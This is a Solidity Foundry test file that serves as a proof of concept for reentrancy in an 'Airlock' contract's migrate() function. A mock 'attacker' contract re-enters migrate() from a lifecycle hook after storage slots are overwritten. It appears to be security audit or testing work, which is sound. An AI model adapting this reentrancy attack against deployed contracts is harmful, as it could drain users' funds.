// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import { Airlock } from "../src/Airlock.sol";
import { ERC20 } from "@solmate/tokens/ERC20.sol";
// FIX: Imported StdStorage and stdStorage properly
import { StdStorage, Test, console2, stdStorage } from "forge-std/Test.sol";

// -----------------------------------------------------------------------
// 1. Concrete Token Wrapper
// -----------------------------------------------------------------------
contract TestToken is ERC20 {
    constructor(string memory name, string memory symbol, uint8 decimals) ERC20(name, symbol, decimals) { }

    /// @dev Satisfies ILockablePoolToken interface called during migrate()
    function unlockPool() external { }

    /// @dev Satisfies contract ownership transfer expectations during migrate()
    function transferOwnership(address) external { }
}

// -----------------------------------------------------------------------
// 2. Dual-Purpose Mock Target & Reentrancy Attacker
// -----------------------------------------------------------------------
contract MockMigrationTarget {
    address public airlock;
    address public targetAsset;
    uint256 public callCount;

    constructor(address _airlock, address _targetAsset) {
        airlock = _airlock;
        targetAsset = _targetAsset;
    }

    /// @dev Intercepts the mid-execution lifecycle hook of Airlock.migrate()
    function exitLiquidity(address) external {
        callCount++;

        // Trigger the reentrant call on the very first execution flight
        if (callCount == 1) {
            console2.log("--- Launching Reentrant Attack Call ---");
            Airlock(payable(airlock)).migrate(targetAsset);
        }
    }

    /// @dev Catch-all fallback to safely absorb any other configurations/calls
    /// (such as interactions intended for the timelock or liquidityMigrator)
    fallback() external payable { }

    receive() external payable { }
}

// -----------------------------------------------------------------------
// 3. Complete Proof of Concept Suite
// -----------------------------------------------------------------------
contract RealReentrancyTest is Test {
    // FIX: Using the correct forge-std library name
    using stdStorage for StdStorage;

    Airlock public airlock;
    TestToken public asset;
    MockMigrationTarget public mockTarget;

    uint256 public constant INITIAL_LIQUIDITY = 1000 ether;

    function setUp() public {
        // 1. Deploy the Concrete Test Token with proper constructor args
        asset = new TestToken("Test Token", "TST", 18);

        // 2. Deploy the real target contract
        airlock = new Airlock(address(this));

        // 3. Deploy the custom lifecycle interceptor/attacker
        mockTarget = new MockMigrationTarget(address(airlock), address(asset));

        // 4. Seed the Airlock contract with initial liquidity
        deal(address(asset), address(airlock), INITIAL_LIQUIDITY);

        // 5. Overwrite the AssetData struct slots inside Airlock's mapping.
        for (uint256 i = 0; i < 8; i++) {
            stdstore.target(address(airlock)).sig(airlock.getAssetData.selector).with_key(address(asset)) // <--- FIXED: with_key instead of withKey
                .depth(i).checked_write(address(mockTarget));
        }
    }

    function test_real_migrate_reentrancy() public {
        console2.log("Initial Airlock Balance:", asset.balanceOf(address(airlock)));
        console2.log("Starting initial migration flight...");

        // Action: Initiate the top-level migration call
        airlock.migrate(address(asset));

        console2.log("--- Migration Lifecycle Complete ---");
        console2.log("Total exitLiquidity calls intercepted:", mockTarget.callCount());

        // Assertion: If the function lacks a reentrancy guard or a proper checks-effects-interactions
        // pattern, the execution count will be 2 (one for the nested flight, one for the outer flight).
        assertTrue(mockTarget.callCount() > 1, "Reentrancy Failed: migrate was not entered recursively");
    }
}
